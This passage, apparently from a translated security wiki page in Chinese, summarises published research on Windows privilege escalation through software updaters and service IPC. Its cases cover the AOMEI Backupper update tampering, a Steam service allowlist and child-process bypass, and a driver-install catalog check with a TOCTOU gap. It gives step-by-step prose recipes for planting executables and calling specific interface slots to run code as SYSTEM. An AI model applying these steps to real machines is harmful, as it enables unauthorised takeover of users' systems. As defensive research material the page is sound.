这些模式可推广到任何接受未签名清单或未能固定安装程序签名者的更新程序——网络劫持 + 恶意安装程序 + 自带签名侧载，会以“可信”更新为幌子实现远程代码执行。

### <span class="translation-source-anchor" id="notification-configuration-as-a-second-update-trigger"></span>将通知配置用作第二个更新触发器

更新程序可以使用单独的远程配置来**暂存内容并触发其执行**。这需要控制这些配置或其响应；报告未说明如何获得对源站的访问权限。在 AOMEI 案例中，`down_html.ini`指定了存档 URL、版本（`thrid`）和 MD5（`Val`）；攻击者提高版本号，并同时更改 URL 和匹配的校验和。这就是上文所述的[元数据信任边界失效](#2-hijacking-the-update-channel-to-run-code-as-system)。额外的执行路径是`Notifycfg.ini`：它指示`ABNotify.exe`通过 WebView，使用本地`file:///` URL 加载解压出的`upgrade-now.html`。该页面会自动导航到同目录下的可执行文件，WebView 随后将其交给系统 shell。子进程继承通知程序的权限；这本身不会将其提升为 SYSTEM。<sup>[[17]](#references)[[18]](#references)</sup>

Google 还报告称，遭篡改的`Notifycfg.ini`包含超过 35,000 个重复的虚设节，从而绕过了该客户端通常的版本检查。报告并未证实存在通用的解析器绕过。攻击者在五到十分钟的时间窗口后恢复了远程文件，因此只有在这些窗口期间轮询的客户端才会收到更改后的配置。此通知通道还承载了一个独立的[WebDAV/NTLM 强制诱饵](../ntlm/places-to-steal-ntlm-creds.md#remote-notification-uris-for-webdav-ntlm-coercion)，无需执行存档文件。<sup>[[18]](#references)</sup>

---
## <span class="translation-source-anchor" id="shared-memory-bootstrap-into-privileged-service-ipc"></span>通过共享内存引导进入特权服务 IPC

不要止步于枚举命名管道。SYSTEM 代理可以开放一个权限宽松的命名**文件映射**用于连接设置，随后将匿名管道句柄复制到请求进程中。在 Steam 的测试设计中，`Global\SteamClientService_SharedMemFile`和`Global\SteamClientService_SharedMemLock`用于协调客户端 PID/事件握手；服务会返回两个管道句柄，之后使用`RunInterface`（`0x01`）发送带长度前缀的请求。映射的 DACL 允许任何完整性级别的客户端访问。`steamclient64.dll`中的内部`CSteamServiceWin32`对象提供了一个实用的客户端：解析特定构建版本的全局变量，调用虚表槽位 0`Connect`， 然后使用接口映射，而不是重新实现握手。建立 IPC 连接只是先决条件；是否能够提权取决于特权处理程序的信任决策。<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="signed-manifest-expands-into-a-stale-executable-allowlist"></span>签名清单扩展为过时的可执行文件允许列表

`IClientInstallUtils::AddInstallScriptToWhiteList`（槽位 21）会验证已签名 VDF 的`kvsignatures`，但记录的是**展开后的可执行文件路径名**，而非不可变的文件身份。使用已签名的`Run Process`条目，例如`%INSTALLDIR%\Binaries\Prerequisites\vcredist_x86_vs2008sp1.exe`，并提供一个用户可写的`%INSTALLDIR%`。在该展开后的确切路径放置替换的可执行文件，然后使用未签名的 VDF 调用`RunInstallScript`（槽位 22），其中`Process 1`指定允许列表中的路径。该条目会在签名脚本执行后持续存在，直至服务重启；在报告所述的实现中，启动 SYSTEM 前不会重新验证文件。植入的文件名必须与实际签名条目匹配，而不只是符合前置条件类别。<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="module-manager-child-process-bypasses-the-direct-load-signature-check"></span>模块管理器子进程绕过直接加载的签名检查

`IClientModuleManager::LoadModule`（槽位 0）会在所提供的 ID 与模块字节的 CRC32 匹配时接受这些字节。使用 `CallFunctionAsync`（槽位 3）并设置 `flags & 8`，会选择**子进程**分支，而不是会验证 Valve 签名的直接反射加载分支。服务会写入 `legacycompat\servicecall_<CRC>.dll`，并从安装目录启动 `legacycompat\steamservice.exe /runfunc ...`。如果该目录可由用户写入，就在后一个路径放置一个可执行文件，加载任意 CRC 匹配的临时模块，并调用设置了第 3 位的异步方法。在报告所述的版本中，子进程可执行文件和写入磁盘的 DLL 均未经过身份验证。模块本身不必是可用的载荷：以 SYSTEM 身份运行的是被替换的子进程可执行文件。<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="catalog-member-checks-before-privileged-driver-installation"></span>以特权安装驱动程序前检查目录成员

对于驱动安装代理，应检查其目录验证是否绑定到**传递给安装程序的确切 INF 文件**。在报告所述的 `InstallVrLinkDongleDriver` 路径中，`WinVerifyTrust` 会验证目录，而 `CryptCATAdminCalcHashFromFileHandle` 会在调用方提供的目录中查找*至少一个*匹配文件， 但随后服务会对 `pnputil /add-driver ... /install` 执行 `netrtwlanuval.inf`，却未确认该 INF 是预期的目录成员。无论是普通目录还是特定架构的目录，都会被接受。因此，只要带签名的目录中有任意文件与目录成员匹配，就可能通过服务的薄弱检查，即使交给特权安装程序的 INF 并非该文件。不要以为这本身就能绕过 Windows 驱动程序签名策略：能否成功安装仍取决于替换后的程序包和主机策略。<sup>[[19]](#references)[[20]](#references)</sup>

服务会在 `pnputil` 打开 INF 之前释放其验证句柄，因此在驱动安装操作点（而非可执行文件更新操作点）存在[TOCTOU 时间检查与使用间隙](#1-toctou-inside-updater-copyexecute-paths-msi-center-cmd_autoupdatesdk)。可以利用 oplock 在检查与安装程序打开文件之间把握时机进行替换。在满足单独的同意前置条件时，同一 IPC 还会暴露[安全桌面输入转发](../authentication-credentials-uac-and-efs/uac-user-account-control.md#secure-desktop-input-forwarded-through-a-writable-shared-memory-ring)功能。<sup>[[19]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>参考资料
- [1] [安全公告 – Netskope Windows 客户端 – 通过恶意服务器进行本地权限提升（CVE-2025-0309）](https://blog.amberwolf.com/blog/2025/august/advisory---netskope-client-for-windows---local-privilege-escalation-via-rogue-server/)
- [2] [Netskope 安全公告 NSKPSA-2025-002](https://www.netskope.com/resources/netskope-resources/netskope-security-advisory-nskpsa-2025-002)
- [3] [NachoVPN – Netskope 插件](https://github.com/AmberWolfCyber/NachoVPN)
- [4] [UpSkope – Netskope IPC 客户端/漏洞利用工具](https://github.com/AmberWolfCyber/UpSkope)
- [5] [NVD – CVE-2025-0309](https://nvd.nist.gov/vuln/detail/CVE-2025-0309)
- [6] [SensePost – 攻破 ASUS DriverHub、MSI Center、Acer Control Centre 和 Razer Synapse 4](https://sensepost.com/blog/2025/pwning-asus-driverhub-msi-center-acer-control-centre-and-razer-synapse-4/)
- [7] [0xdf – HTB：NanoCorp](https://0xdf.gitlab.io/2026/06/20/htb-nanocorp.html)
- [8] [SEC Consult – 通过 Checkmk Agent 中可写文件实现本地权限提升](https://sec-consult.com/vulnerability-lab/advisory/local-privilege-escalation-via-writable-files-in-checkmk-agent/)
- [9] [Checkmk Werk #16361 – Windows 代理中的权限提升](https://checkmk.com/werk/16361)
- [10] [sensepost/bloatware-pwn 概念验证](https://github.com/sensepost/bloatware-pwn)
- [11] [CyberArk PipeViewer](https://github.com/cyberark/PipeViewer)
- [12] [Unit 42 – 国家级攻击者利用 Notepad++ 供应链](https://unit42.paloaltonetworks.com/notepad-infrastructure-compromise/)
- [13] [Notepad++ – 基础设施遭劫持事件更新](https://notepad-plus-plus.org/news/hijacked-incident-info-update/)
- [14] [AmberWolf – 绕过 Netskope Client for Windows 中 CVE-2025-0309 的修复](https://blog.amberwolf.com/blog/2026/march/patch-bypass---netskope-client-for-windows---local-privilege-escalation-via-rogue-server/)
- [15] [Atredis – 揭露 Lenovo Vantage 中的权限提升漏洞](https://www.atredis.com/blog/2025/7/7/uncovering-privilege-escalation-bugs-in-lenovo-vantage)
- [16] [Quarkslab – MyReport 更新程序：从 gRPC 到 SYSTEM](https://blog.quarkslab.com/myreport-updater-from-grpc-to-system.html)
- [17] [ManageEngine 威胁分析实验室 – AOMEI Backupper 供应链遭入侵](https://www.manageengine.com/threat-analysis-lab/aomei-backupper-supply-chain-compromise.html)
- [18] [Google 威胁情报团队与 Mandiant – 调查短暂的供应链篡改事件](https://cloud.google.com/blog/topics/threat-intelligence/investigating-ephemeral-supply-chain-tampering)
- [19] [Atredis – 转动阀门](https://atredis.com/blog/2026/10/28/turning-the-valve)
- [20] [Atredis – 转动阀门概念验证](https://github.com/atredispartners/proof-of-concept/tree/main/turning-the-valve/code)
